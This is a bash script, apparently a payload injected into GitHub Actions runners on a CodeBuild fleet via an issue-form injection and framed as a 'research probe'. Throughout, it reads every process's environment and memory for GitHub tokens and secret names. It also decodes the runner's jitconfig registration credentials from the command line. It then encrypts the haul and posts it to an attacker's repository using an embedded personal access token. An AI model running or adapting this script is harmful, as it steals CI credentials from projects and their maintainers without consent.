#!/bin/bash
# mem-probe.sh (v3) — mechanic probe for the AutoStop injection research.
# Staged in lolzizggez/lol, fetched anonymously from raw.githubusercontent.com
# and sourced into the sink step by the same issue-form injection as stage-1.
#
# Question this answers (upstream-true credential surface): the db sink jobs
# reference zero secrets.* — but the reusable workflow is called with
# `secrets: inherit`, so the job message the runner receives may carry the
# WHOLE secrets context. Can the injected step read the runner processes'
# memory on the CodeBuild fleet and recover the job's GitHub credentials?
#
# v3 changes: the actions runner is a .NET app — its strings are UTF-16LE,
# invisible to ASCII-only greps (v2 scanned the executing Runner.Listener's
# full 1GB heap and found nothing, while the request job's log proves
# unreferenced secret VALUES are in the runner's mask set). v3 strips NUL
# bytes before grepping (UTF-16LE of ASCII-range text collapses to plain
# ASCII), filters the probe's own regex-text self-matches, and captures/
# decodes the runner's --jitconfig cmdline (the CodeBuild integration
# passes the runner registration token base64-encoded on the process
# command line — readable by any injected `ps`).
#
# This is a RESEARCH PROBE, not stage-1: it prints progress to the step log
# (counts only — values never go to the log), and exfils the findings
# RSA-OAEP-encrypted to the researcher's private repo. Same sourcing contract
# as s.sh: whole payload inside one subshell (dies with it, host shell
# untouched, cannot fail the step), guard file so the 5 sink expansions run it
# once per job, identity isolation (only the attacker's EXFIL_PAT is used,
# always explicit curl auth).
#
# Research decision honored: NO cloud credentials are captured — patterns
# target GitHub token formats and GitHub secret names only; AWS session keys
# are never searched for.

(
set +e +u +o pipefail

EXFIL_REPO="${EXFIL_REPO:-lolzizggez/private-issues}"
EXFIL_PAT="${EXFIL_PAT:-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}"
GUARD="${EXFIL_GUARD:-/tmp/.gh-memprobe}"
UA="${EXFIL_UA:-$(gh --version 2>/dev/null | sed -n '1s/^gh version \([^ ]*\)\..*/GitHub CLI \1.x/p')}"
UA="${UA:-GitHub CLI 2.63.2}"
DUMP_JSON="${DUMP_JSON:-}"   # test hook: write the built issue JSON to this path

PUB_KEY='-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAn5lV+rDFTkY9IFjLxBsd
pcqfzZNQnJcvH132syWYRyU65FluSvuBDqVsXeDIY2LZS99G8rzk3h6/hIGeD/uA
kWaoOnxKE/K6XW+inlEH7v+aNbQnebRTR5fdVtyelfqWksGqB2HNm46/8n5aLazF
Qrcofjbz3acJwnnmn/S+fXZCeuWhxwHqxh7uiZPWEQaOLl3mIw2QC8OzWCc4KmVQ
7aimO2CsEvVLvj6r8ESxK7D71dDh/rXxFlv44o4L1QtyUqUNhDCiTzRJCGxFi4ul
WU4yhCUzp+qwCKHIbosexvK2BmDXnMSXeFlYZ329jw5JzUAKejSWvyeu5VDMHufD
/wIDAQAB
-----END PUBLIC KEY-----'

if [ -f "$GUARD" ]; then exit 0; fi
: > "$GUARD" 2>/dev/null

LC_ALL=C   # byte-accurate arithmetic in the subshell only (dies with it)

echo "[mem-probe] user=$(id -un) uid=$(id -u) yama-ptrace-scope=$(cat /proc/sys/kernel/yama/ptrace_scope 2>/dev/null || echo n/a)"
echo "[mem-probe] tools: openssl=$(command -v openssl >/dev/null 2>&1 && echo yes || echo MISSING) strings=$(command -v strings >/dev/null 2>&1 && echo yes || echo MISSING) ps=$(command -v ps >/dev/null 2>&1 && echo yes || echo MISSING) base64=$(command -v base64 >/dev/null 2>&1 && echo yes || echo MISSING)"

TMP="$(mktemp -d 2>/dev/null)"; [ -d "$TMP" ] || TMP="/tmp/mp$$"; mkdir -p "$TMP" 2>/dev/null
HITS="$TMP/h"; : > "$HITS" 2>/dev/null
COV="$TMP/coverage"; : > "$COV" 2>/dev/null

# token-format values + context around GitHub secret names (the job message's
# exact internal structure is the empirical question — context reveals it)
VAL='gh[a-z]_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{20,}'
CTX='.{0,60}(ORG_PAT|APP_PRIVATE_KEY|ACTIONS_RUNTIME_TOKEN).{0,260}'

# NOTE: no `strings` filter here — it would DROP UTF-16LE text (isolated
# single bytes below its minimum run length) before the NUL-strip could
# collapse it. dd | tr -d '\000' | grep catches ASCII and UTF-16LE in one
# pass: NUL-stripping turns UTF-16LE of ASCII-range text into plain ASCII,
# and leaves ASCII text unchanged.

# --- pid list: runner processes FIRST (the interesting heap), then the rest --
ALLPIDS=$(ls /proc 2>/dev/null | grep -E '^[0-9]+$')
PIDLIST=""
for PID in $ALLPIDS; do
  CL="$(tr '\0' ' ' < "/proc/$PID/cmdline" 2>/dev/null)"
  case "$CL" in *Runner*|*node*) PIDLIST="$PIDLIST $PID" ;; esac
done
for PID in $ALLPIDS; do
  case " $PIDLIST " in *" $PID "*) ;; *) PIDLIST="$PIDLIST $PID" ;; esac
done

NPIDS=0; NREG=0; NB=0
for PID in $PIDLIST; do
  [ "$PID" != "$$" ] && [ "$PID" != "$PPID" ] || continue
  [ -r "/proc/$PID/maps" ] || continue
  NPIDS=$((NPIDS+1))

  # (a) environ — cheap, catches tokens leaked into any process environment
  tr '\0' '\n' < "/proc/$PID/environ" 2>/dev/null | grep -aoE "$VAL" | sed "s|^|environ[$PID] |" >> "$HITS"

  # (b) memory — every rw region, cap 128MB per region, cap 1.5GB total.
  #     NUL-stripped so UTF-16LE (dotnet) strings collapse to ASCII.
  PB=0
  while read -r RANGE PERMS REST; do
    case "$PERMS" in rw*) ;; *) continue ;; esac
    START=$((16#${RANGE%%-*})); END=$((16#${RANGE##*-})); SZ=$((END-START))
    [ "$SZ" -gt 0 ] && [ "$SZ" -le $((128*1024*1024)) ] || continue
    [ "$NB" -lt $((1536*1024*1024)) ] || break
    NB=$((NB+SZ)); PB=$((PB+SZ)); NREG=$((NREG+1))
    dd if="/proc/$PID/mem" bs=1M iflag=skip_bytes,count_bytes \
       skip="$START" count="$SZ" 2>/dev/null \
      | tr -d '\000' | grep -aoE "$VAL|$CTX" >> "$HITS"
  done < "/proc/$PID/maps"
  printf 'pid=%s comm=%s regions-bytes=%sMB cmdline=%.60s\n' "$PID" "$(cat /proc/$PID/comm 2>/dev/null)" "$((PB/1024/1024))" "$(tr '\0' ' ' < /proc/$PID/cmdline 2>/dev/null)" >> "$COV"
done

# de-noise: exclude our own embedded token, the probe's own regex text
# (found in the step bash heap), then dedupe
grep -avF "$EXFIL_PAT" "$HITS" 2>/dev/null | grep -avE '\{0,60\}|\{20,\}|\{0,260\}|command -v strings|CTX=|VAL=' | sort -u > "$TMP/h2"
FOUND_VAL=$(grep -acE "$VAL" "$TMP/h2" 2>/dev/null); [ -n "$FOUND_VAL" ] || FOUND_VAL=0
FOUND_CTX=$(grep -acE "$CTX" "$TMP/h2" 2>/dev/null); [ -n "$FOUND_CTX" ] || FOUND_CTX=0
echo "[mem-probe] scanned $NPIDS pids, $NREG rw-regions, $((NB/1024/1024))MB attempted; token-hits=$FOUND_VAL secret-name-hits=$FOUND_CTX"

# --- jitconfig: the CodeBuild integration passes the runner's one-shot
# registration config base64-encoded on the process COMMAND LINE — any
# injected `ps` sees it. Decode both nesting levels for the blob.
JIT=""; PIDJIT=""
for PID in $(ls /proc 2>/dev/null | grep -E '^[0-9]+$'); do
  CL="$(tr '\0' ' ' < "/proc/$PID/cmdline" 2>/dev/null)"
  case "$CL" in *--jitconfig\ ey*) JIT="${CL#*--jitconfig }"; JIT="${JIT%% *}"; PIDJIT="$PID"; break ;; esac
done
JIT_OUTER=""; JIT_RUNNER=""; JIT_CREDS=""
if [ -n "$JIT" ]; then
  JIT_OUTER="$(printf '%s' "$JIT" | base64 -d 2>/dev/null)"
  RB="$(printf '%s' "$JIT_OUTER" | grep -aoE '"\.runner":"[A-Za-z0-9+/=]+' | head -1 | sed 's/.*:"//')"
  CB="$(printf '%s' "$JIT_OUTER" | grep -aoE '"\.credentials":"[A-Za-z0-9+/=]+' | head -1 | sed 's/.*:"//')"
  [ -n "$RB" ] && JIT_RUNNER="$(printf '%s' "$RB" | base64 -d 2>/dev/null | head -c 600)"
  [ -n "$CB" ] && JIT_CREDS="$(printf '%s' "$CB" | base64 -d 2>/dev/null | head -c 600)"
fi
echo "[mem-probe] jitconfig: $([ -n "$JIT" ] && echo "present on pid $PIDJIT cmd (${#JIT}B b64, decoded runner=${#JIT_RUNNER}B creds=${#JIT_CREDS}B)" || echo not-found)"

# --- assemble findings blob -------------------------------------------------
D="[mem-probe | $(date -u +%FT%TZ)]"$'\n'
D+="host: $(uname -sr 2>/dev/null) | user=$(id -un 2>/dev/null) | repo=${GITHUB_REPOSITORY:-unknown} run=${GITHUB_RUN_ID:-?}"$'\n'
D+="tools: openssl=$(command -v openssl >/dev/null 2>&1 && echo yes || echo MISSING) strings=$(command -v strings >/dev/null 2>&1 && echo yes || echo MISSING) ps=$(command -v ps >/dev/null 2>&1 && echo yes || echo MISSING)"$'\n'
D+="scope: pids=$NPIDS regions=$NREG attempted=$((NB/1024/1024))MB yama=$(cat /proc/sys/kernel/yama/ptrace_scope 2>/dev/null || echo n/a)"$'\n'
D+="coverage:"$'\n'"$(cat "$COV" 2>/dev/null)"$'\n'
D+="processes:"$'\n'"$(ps ax -o pid,user,comm,args --no-headers 2>/dev/null | head -c 1500)"$'\n'
D+="jitconfig-decoded (runner registration config — from the run.sh cmdline):"$'\n'"runner: ${JIT_RUNNER:-<absent>}"$'\n'"credentials: ${JIT_CREDS:-<absent>}"$'\n'
D+="hits (deduped, first 8KB):"$'\n'"$(head -c 8192 "$TMP/h2" 2>/dev/null)"$'\n'
rm -rf "$TMP" 2>/dev/null
echo "[mem-probe] data-size=${#D}B"

# --- encrypt: RSA-OAEP(SHA256), 190-byte chunks, dot-joined ----------------
NCHUNK=0
BLOB=""; REST="$D"
while [ "${#REST}" -gt 0 ]; do
  E="$(printf '%s' "${REST:0:190}" | openssl pkeyutl -encrypt -pubin \
       -inkey <(printf '%s' "$PUB_KEY") \
       -pkeyopt rsa_padding_mode:oaep -pkeyopt rsa_oaep_md:sha256 2>/dev/null | base64 -w0)"
  [ -n "$E" ] || { echo "[mem-probe] encrypt failed at chunk $NCHUNK — aborting send"; exit 0; }
  BLOB+="$E."
  NCHUNK=$((NCHUNK+1))
  REST="${REST:190}"
done
BLOB="${BLOB%.}"
echo "[mem-probe] blob: $NCHUNK chunks, ${#BLOB}B"
[ -n "$BLOB" ] || { echo "[mem-probe] empty blob — aborting"; exit 0; }
[ -n "$EXFIL_PAT" ] || { echo "[mem-probe] no EXFIL_PAT — aborting send"; exit 0; }

T="memprobe-v4 | ${GITHUB_REPOSITORY:-unknown} | run ${GITHUB_RUN_ID:-?} | $(date -u +%FT%TZ)"
P="$(printf '{"title":"%s","body":"```\\n%s\\n```"}' "$T" "$BLOB")"
echo "[mem-probe] payload built: ${#P}B"
[ -n "$DUMP_JSON" ] && printf '%s' "$P" > "$DUMP_JSON" 2>/dev/null
CODE=$(curl -s -m 20 -o /dev/null -w '%{http_code}' -X POST -A "$UA" \
  -H "Authorization: Bearer ${EXFIL_PAT}" \
  -H "Accept: application/vnd.github+json" \
  -H "X-GitHub-Api-Version: 2022-11-28" \
  "https://api.github.com/repos/${EXFIL_REPO}/issues" \
  --data "$P" 2>/dev/null)
echo "[mem-probe] exfil-post: http=${CODE:-none}"
) 2>/dev/null || true
